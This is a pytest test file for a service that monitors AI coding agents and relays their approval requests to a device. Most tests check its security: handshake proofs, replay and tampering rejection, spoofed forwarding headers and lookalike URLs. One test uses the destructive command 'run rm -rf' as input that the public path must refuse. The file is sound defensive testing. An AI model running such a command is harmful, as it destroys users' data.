        await rig.watcher.update("claude", "a", name="api", state="working")
        rig.now += 1800
        await rig.watcher.update("codex", "b", name="web", state="working")  # two at once for the next 30 min
        rig.now += 1800
        await rig.watcher.update("claude", "a", name="api", state="finished")
        await rig.watcher.update("codex", "b", name="web", state="finished")
        t = rig.watcher.agent_time()
        assert (t["busy"], t["agents"], t["peak"]) == (3600, 5400, 2)  # 1 h of the clock, 1.5 agent-hours, 2 at once
        await rig.watcher.tick()
        assert rig.said[-1] == (milestone_line(1), False) and milestone_line(1) == "One hour of agent work today. Good start."
        said = len(rig.said)
        await rig.watcher.tick()
        assert len(rig.said) == said  # each hour once
        saved = rig.watcher.export_day()
        later = Rig()
        later.now = rig.now
        later.watcher.restore_day(json.loads(json.dumps(saved)))
        assert later.watcher.agent_time()["busy"] == 3600  # survives a restart the same day
        await later.watcher.tick()
        assert later.said == []  # and the hour already said is not said again
        later.today = "tue"
        await later.watcher.tick()
        assert later.watcher.agent_time() == {"busy": 0, "agents": 0, "peak": 0}  # a new day starts at zero
        assert duration(11520) == "3h 12m" and duration(45 * 60) == "45m"

    run(scenario)


def test_focus_mode_keeps_the_hourly_line_quiet():
    async def scenario():
        rig = Rig()
        rig.watcher.focus = True
        await rig.watcher.update("claude", "a", name="api", state="working")
        rig.now += 3700
        await rig.watcher.tick()
        assert rig.said == []

    run(scenario)


def test_hide_sets_a_waiting_row_aside_until_it_asks_something_new():
    from watch import REMINDER_SECONDS

    async def scenario():
        rig = Rig(stale_ttl=7200)
        await rig.watcher.update("devin", "d1", name="flaky checkout", state="waiting", detail="Mock it?")
        shown = rig.watcher.session("devin", "d1").wait
        await rig.watcher.update("devin", "d1", name="flaky checkout", state="waiting", detail="Retry it?", fresh=True)
        assert not rig.watcher.set_aside("devin", "d1", shown)  # a newer request, even within the same second
        await rig.watcher.update("codex", "c1", name="api", state="working")
        assert not rig.watcher.set_aside("codex", "c1", rig.watcher.session("codex", "c1").wait)  # only a wait
        assert rig.watcher.set_aside("devin", "d1", rig.watcher.session("devin", "d1").wait)
        snap = rig.watcher.snapshot()
        assert [s["id"] for s in snap["sessions"]] == ["codex:c1"] and snap["mood"] == "working"
        assert rig.watcher.waiting() == [] and rig.watcher.state_of("devin", "d1") == "waiting"  # its source still knows
        said = len(rig.said)
        await rig.watcher.update("devin", "d1", name="flaky checkout", state="waiting", detail="Retry it?")  # re-read
        rig.now += REMINDER_SECONDS + 1
        await rig.watcher.tick()
        assert [s["id"] for s in rig.watcher.snapshot()["sessions"]] == ["codex:c1"] and len(rig.said) == said
        await rig.watcher.update("devin", "d1", name="flaky checkout", state="waiting", detail="Ship it?", fresh=True)
        assert rig.watcher.snapshot()["sessions"][0]["id"] == "devin:d1"
        assert rig.said[-1] == ("Devin needs you on flaky checkout. Ship it?", True)  # a new request is news again
        assert rig.watcher.set_aside("devin", "d1", rig.watcher.session("devin", "d1").wait)
        await rig.watcher.update("devin", "d1", name="flaky checkout", state="finished", detail="PR 483 is open")
        assert rig.said[-1] == ("Devin finished flaky checkout. PR 483 is open.", False)  # a change is announced
        assert len(rig.watcher.snapshot()["sessions"]) == 2
        await rig.watcher.update("devin", "d1", name="flaky checkout", state="waiting", detail="Merge it?", fresh=True)
        assert rig.watcher.set_aside("devin", "d1", rig.watcher.session("devin", "d1").wait)
        rig.now += 7201
        await rig.watcher.tick()
        assert rig.watcher.session("devin", "d1") is None  # a hidden wait nothing refreshes expires like any row

    run(scenario)


def test_hide_on_a_needs_you_row_from_the_device(tmp_path):
    import threading

    app = create_watch_app(SECRET, usage_file=None, speaker=WavSpeaker(tmp_path), card_seconds=60, approvals=True,
                           approval_seconds=5)
    headers = {"X-Beaver-Token": SECRET}

    def ask(sid):
        return {"session_id": sid, "cwd": "/tmp/app", "hook_event_name": "PermissionRequest", "tool_name": "Write"}

    def rows(ws, until):
        while True:
            msg = ws.receive_json()
            if msg.get("type") == "state" and until({s["id"]: s for s in msg["sessions"]}):
                return {s["id"]: s for s in msg["sessions"]}

    with TestClient(app) as client:
        with client.websocket_connect(f"/watch/ws?token={SECRET}") as ws, client.websocket_connect(f"/ws?token={SECRET}") as dev:
            ws.receive_json(); dev.receive_json()
            client.post("/hook/claude", json=ask("s1"), headers=headers)  # a request the beaver cannot answer
            wait = rows(ws, lambda r: "claude:s1" in r)["claude:s1"]["wait"]
            dev.send_json({"type": "clear_row", "key": "claude:s1", "wait": wait - 1})  # an older state than this one
            dev.send_json({"type": "clear_row", "key": "claude:s1"})  # an older beaver: only finished rows go
            client.post("/hook/claude", json={**ask("s2"), "hook_event_name": "UserPromptSubmit"}, headers=headers)
            assert "claude:s1" in rows(ws, lambda r: "claude:s2" in r)
            dev.send_json({"type": "clear_row", "key": "claude:s1", "wait": wait})
            rows(ws, lambda r: "claude:s1" not in r)
            # A request the beaver can still answer stays up, and hiding never answers it.
            results = []
            thread = threading.Thread(target=lambda: results.append(
                client.post("/hook/claude/permission", json=ask("s3"), headers=headers)))
            thread.start()
            held = rows(ws, lambda r: "claude:s3" in r)["claude:s3"]
            dev.send_json({"type": "clear_row", "key": "claude:s3", "wait": held["wait"]})
            client.post("/hook/claude", json={**ask("s4"), "hook_event_name": "UserPromptSubmit"}, headers=headers)
            assert "claude:s3" in rows(ws, lambda r: "claude:s4" in r)
            thread.join(10)
            assert results and results[0].status_code == 200 and "behavior" not in results[0].text  # Mac's own dialog


def test_open_on_mac_opens_a_devin_session_page(tmp_path, monkeypatch):
    import watch_serve

    opened = []

    async def fake_exec(*args, **kwargs):
        opened.append(args)

        class P:
            async def wait(self):
                return 0
        return P()

    monkeypatch.setattr(watch_serve, "DESKTOP", True)
    monkeypatch.setattr(watch_serve.asyncio, "create_subprocess_exec", fake_exec)
    app = create_watch_app(SECRET, usage_file=None, speaker=WavSpeaker(tmp_path), devin_client=FakeDevin(),
                           transcripts=None, codex_index=None, devin_poll_seconds=3600)
    with TestClient(app) as client:
        with client.websocket_connect(f"/ws?token={SECRET}") as dev:
            dev.send_json({"type": "hello", "stream": True, "board": True})
            dev.send_json({"type": "open_row", "key": "devin:devin-" + "a" * 32})
            for _ in range(50):
                if opened:
                    break
                time.sleep(0.05)
    assert opened and opened[0][-1] == "https://app.devin.ai/sessions/" + "a" * 32


@pytest.mark.parametrize("url", ["https://app.devin.ai.example.org/", "https://app.devin.ai@other.example/"])
def test_open_on_mac_refuses_a_non_devin_page_from_the_api(monkeypatch, url):
    from unittest.mock import AsyncMock
    import watch_serve

    opened = AsyncMock()
    monkeypatch.setattr(watch_serve, "DESKTOP", True)
    monkeypatch.setattr(watch_serve.asyncio, "create_subprocess_exec", opened)
    devin = FakeDevin()
    sid = "a" * 32  # even with a valid fallback id, reject the supplied link
    session = _session(sid, "app", "working")
    session.url = url
    devin.sessions = [session]
    app = create_watch_app(SECRET, usage_file=None, devin_client=devin)
    with TestClient(app) as client:
        assert app.state.watcher.state_of("devin", sid) == "working"
        say = AsyncMock()
        monkeypatch.setattr(app.state.watcher, "say", say)
        client.portal.call(app.state.device._on_open_row, f"devin:{sid}")
        say.assert_awaited_once_with("I can't open that one from here. Open it on your Mac.")
        opened.assert_not_called()


def test_away_mode_hands_the_beaver_the_public_name_and_a_forwarded_page_is_not_this_mac(tmp_path, monkeypatch):
    """Dec 15: Tailscale Funnel reaches the service on loopback; a proxied token page must not count as this Mac."""
    monkeypatch.setenv("BEAVER_REMOTE_HOST", "beaver-mac.example.ts.net")
    app = create_watch_app(SECRET, usage_file=None, speaker=WavSpeaker(tmp_path), transcripts=None, codex_index=None)
    with TestClient(app) as client:
        with client.websocket_connect(f"/ws?token={SECRET}") as dev:
            dev.send_json({"type": "hello", "stream": True, "board": True})
            while True:
                frame = dev.receive()
                if frame.get("text") and json.loads(frame["text"]).get("type") == "board":
                    assert json.loads(frame["text"])["remote"] == "beaver-mac.example.ts.net"
                    break
        with pytest.raises(WebSocketDisconnect):
            with client.websocket_connect(f"/ws?token={SECRET}", headers={"X-Forwarded-For": "203.0.113.9"}) as dev:
                dev.receive()


def test_away_mode_edits_only_its_own_lines_in_the_env_file(tmp_path):
    import importlib.util
    spec = importlib.util.spec_from_file_location("away", Path(__file__).resolve().parents[2] / "scripts" / "away.py")
    away = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(away)
    real = tmp_path / "real.env"
    real.write_text("BEAVER_SECRET=keep-me\nBEAVER_REMOTE_HOST=old\n# a note\n")
    link = tmp_path / ".env"
    link.symlink_to(real)
    away.set_env(link, {"BEAVER_REMOTE_HOST": "new.ts.net", "BEAVER_KEEP_AWAKE": "power"})
    assert link.is_symlink() and real.read_text() == "BEAVER_SECRET=keep-me\n# a note\nBEAVER_REMOTE_HOST=new.ts.net\nBEAVER_KEEP_AWAKE=power\n"
    away.set_env(link, {"BEAVER_REMOTE_HOST": None, "BEAVER_KEEP_AWAKE": None})
    assert real.read_text() == "BEAVER_SECRET=keep-me\n# a note\n"


def test_the_handshake_names_its_path_so_a_lan_proof_cannot_be_relayed_through_the_public_name(tmp_path):
    """Dec 15: a LAN proof fails through the public name and vice versa. Both refuse a path-less proof."""
    app = create_watch_app(SECRET, usage_file=None, speaker=WavSpeaker(tmp_path), transcripts=None, codex_index=None)
    mine = "a" * 32
    with TestClient(app) as client:
        def attempt(proof_parts, headers=None):
            with client.websocket_connect("/ws", headers=headers or {}) as ws:
                nonce = ws.receive_json()["nonce"]
                ws.send_json({"type": "auth", "nonce": mine, "proof": _device_mac(*proof_parts(nonce)).hex()})
                try:
                    return ws.receive_json()
                except WebSocketDisconnect as exc:
                    assert exc.code == 4401
                    return None

        public = {"X-Forwarded-For": "203.0.113.9"}
        lan_ok = attempt(lambda n: ("device", "lan", n, mine))
        assert lan_ok and lan_ok["type"] == "welcome"
        assert attempt(lambda n: ("device", "lan", n, mine), public) is None  # a LAN proof relayed to the public name
        wss_ok = attempt(lambda n: ("device", "wss", n, mine), public)
        assert wss_ok and wss_ok["type"] == "welcome"
        assert attempt(lambda n: ("device", "wss", n, mine)) is None  # the other way round
        assert attempt(lambda n: ("device", n, mine)) is None
        assert attempt(lambda n: ("device", n, mine), public) is None  # never through the public name


@pytest.mark.parametrize("problem", ["bit", "replay", "skip", "missing", "direction", "kind", "nonascii"])
def test_bad_frame_closes_before_the_action(problem):
    acted = []

    async def bag_off():
        acted.append(True)

    app = create_watch_app(SECRET, usage_file=None, transcripts=None, codex_index=None)
    app.state.device._on_bag_off = bag_off  # synchronous in the receive loop
    with TestClient(app) as client, client.websocket_connect("/ws") as ws:
        dev = _ProvedDevice(ws)
        assert [dev.receive_json()["type"] for _ in range(2)] == ["state", "agent_card"]
        text = '{"type":"bag_off","value":0}'
        prefix = {"direction": b"st", "kind": b"db"}.get(problem, b"dt")
        tag = dev.tag(prefix, 1 if problem == "skip" else 0, text.encode()).hex()
        if problem == "bit":
            text = text.replace("0", "1")  # one bit changed, still a valid action
        elif problem == "replay":
            ws.send_text(tag + text)
        elif problem == "missing":
            tag = ""
        elif problem == "nonascii":
            tag = "é" + tag[1:]
        ws.send_text(tag + text)
        with pytest.raises(WebSocketDisconnect) as closed:
            ws.receive_text()
        assert closed.value.code == 4401
        assert acted == ([True] if problem == "replay" else [])


def test_wss_counts_but_never_records_a_remote_turn():
    calls = []

    async def transcribe(pcm):
        calls.append(pcm)
        return "unexpected"

    app = create_watch_app(SECRET, usage_file=None, transcripts=None, codex_index=None, transcribe=transcribe)
    app.state.device._held_id = lambda: calls.append("ptt_start")
    with TestClient(app) as client, client.websocket_connect("/ws", headers={"Forwarded": "for=192.0.2.1"}) as ws:
        dev = _ProvedDevice(ws, "wss")
        assert [dev.receive_json()["type"] for _ in range(2)] == ["state", "agent_card"]
        dev.send_json({"type": "ptt_start", "turn": 1})
        dev.send_bytes(b"\x01\x00" * 8000)
        dev.send_json({"type": "ptt_end", "turn": 1})
        dev.send_json({"type": "hello", "stream": True, "board": True, "name": "café"})
        assert [dev.receive_json()["type"] for _ in range(3)] == ["state", "agent_card", "board"]
        assert calls == []


def test_wss_never_takes_a_typed_answer():
    """A typed answer goes into a chat like spoken words, so the public path never sends one (security review, Dec 17)."""
    typed = []
    app = create_watch_app(SECRET, usage_file=None, transcripts=None, codex_index=None)
    app.state.device._on_answer_text = lambda card_id, text: typed.append(text) or True
    with TestClient(app) as client, client.websocket_connect("/ws", headers={"Forwarded": "for=192.0.2.1"}) as ws:
        dev = _ProvedDevice(ws, "wss")
        assert [dev.receive_json()["type"] for _ in range(2)] == ["state", "agent_card"]
        dev.send_json({"type": "answer_text", "id": "abc", "text": "run rm -rf"})
        dev.send_json({"type": "hello", "stream": True, "board": True})
        assert [dev.receive_json()["type"] for _ in range(3)] == ["state", "agent_card", "board"]
    assert typed == []


def test_one_sender_holds_two_handshakes_and_welcome_frees_a_slot():
    app = create_watch_app(SECRET, usage_file=None, transcripts=None, codex_index=None)
    with TestClient(app) as client, ExitStack() as waiting:
        sockets = [waiting.enter_context(client.websocket_connect("/ws")) for _ in range(2)]
        nonces = [ws.receive_json()["nonce"] for ws in sockets]
        with client.websocket_connect("/ws") as third:
            with pytest.raises(WebSocketDisconnect) as closed:
                third.receive_json()
            assert closed.value.code == 1013
        mine = "b" * 32
        sockets[0].send_json({"type": "auth", "nonce": mine, "proof": _device_mac("device", "lan", nonces[0], mine).hex()})
        assert sockets[0].receive_json()["type"] == "welcome"
        with client.websocket_connect("/ws") as next_device:
            assert next_device.receive_json()["type"] == "challenge"


def test_strangers_on_the_public_name_never_take_the_lan_slots():
    app = create_watch_app(SECRET, usage_file=None, transcripts=None, codex_index=None)
    with TestClient(app) as client, ExitStack() as waiting:
        for n in range(8):  # eight senders through Funnel fill the public path's slots
            ws = waiting.enter_context(client.websocket_connect(
                "/ws", headers={"x-forwarded-for": f"spoofed, 203.0.113.{n}", "tailscale-funnel-request": "?1"}))
            assert ws.receive_json()["type"] == "challenge"
        with client.websocket_connect("/ws", headers={"x-forwarded-for": "203.0.113.99"}) as ninth:
            with pytest.raises(WebSocketDisconnect) as closed:
                ninth.receive_json()
            assert closed.value.code == 1013
        with client.websocket_connect("/ws") as home:  # the beaver at home still gets its challenge
            assert home.receive_json()["type"] == "challenge"


@pytest.mark.parametrize("size,binary", [(1024, False), (1025, False), (1024, True)])
def test_device_auth_requires_at_most_one_kib_of_utf8_text(size, binary):
    app = create_watch_app(SECRET, usage_file=None, transcripts=None, codex_index=None)
    with TestClient(app) as client, client.websocket_connect("/ws") as ws:
        nonce, mine = ws.receive_json()["nonce"], "c" * 32
        proof = _device_mac("device", "lan", nonce, mine).hex()
        text = json.dumps({"type": "auth", "nonce": mine, "proof": proof, "pad": "é"}, ensure_ascii=False)
        text += " " * (size - len(text.encode()))  # 1025 bytes still fits in 1024 characters
        if binary:
            ws.send_bytes(text.encode())
        else:
            ws.send_text(text)
        if not binary and size == 1024:
            assert ws.receive_json()["type"] == "welcome"
        else:
            with pytest.raises(WebSocketDisconnect) as closed:
                ws.receive_json()
            assert closed.value.code == 4401


def test_only_tailscales_proxy_on_loopback_is_the_public_path():
    """Sol, Dec 15: forwarding headers count only from this Mac's loopback (Tailscale's proxy). A LAN peer writing them
    itself is still the LAN, and a loopback request without them is this Mac."""
    from types import SimpleNamespace

    from watch_serve import ingress

    def conn(host, **headers):
        return SimpleNamespace(client=SimpleNamespace(host=host), headers=headers)

    assert ingress(conn("127.0.0.1")) == "local"
    assert ingress(conn("127.0.0.1", **{"x-forwarded-for": "203.0.113.9", "tailscale-funnel-request": "?1"})) == "wss"
    assert ingress(conn("192.168.1.20", **{"x-forwarded-for": "203.0.113.9"})) == "lan"
    assert ingress(conn("192.168.1.20")) == "lan"


@pytest.mark.parametrize("beyond", [False, True])
def test_a_beaver_through_the_public_name_turns_approvals_off_unless_allowed_beyond_this_mac(beyond):
    """Sol, Dec 15: away mode turned on after the service started with approvals: the first beaver on the public path
    switches them off, unless BEAVER_APPROVALS_LAN said yes."""
    app = create_watch_app(SECRET, usage_file=None, transcripts=None, codex_index=None, approvals=True,
                           approvals_beyond=beyond)
    funnel = {"x-forwarded-for": "203.0.113.7", "tailscale-funnel-request": "?1"}
    with TestClient(app) as client:
        waiting = client.portal.call(lambda: _open_request(app.state.approvals))
        with client.websocket_connect("/ws", headers=funnel) as raw:
            _ProvedDevice(raw, path="wss").receive_json()
            gate = app.state.approvals
            assert gate.enabled is beyond
            # A request already waiting goes back to the Mac's dialog, and no answer can reach it any more.
            assert waiting.future.done() is not beyond
            assert (gate.decide(waiting.id, "allow") is None) is not beyond


async def _open_request(gate):
    return gate.open("s1", "Bash", {"command": "ls"}, "/tmp")
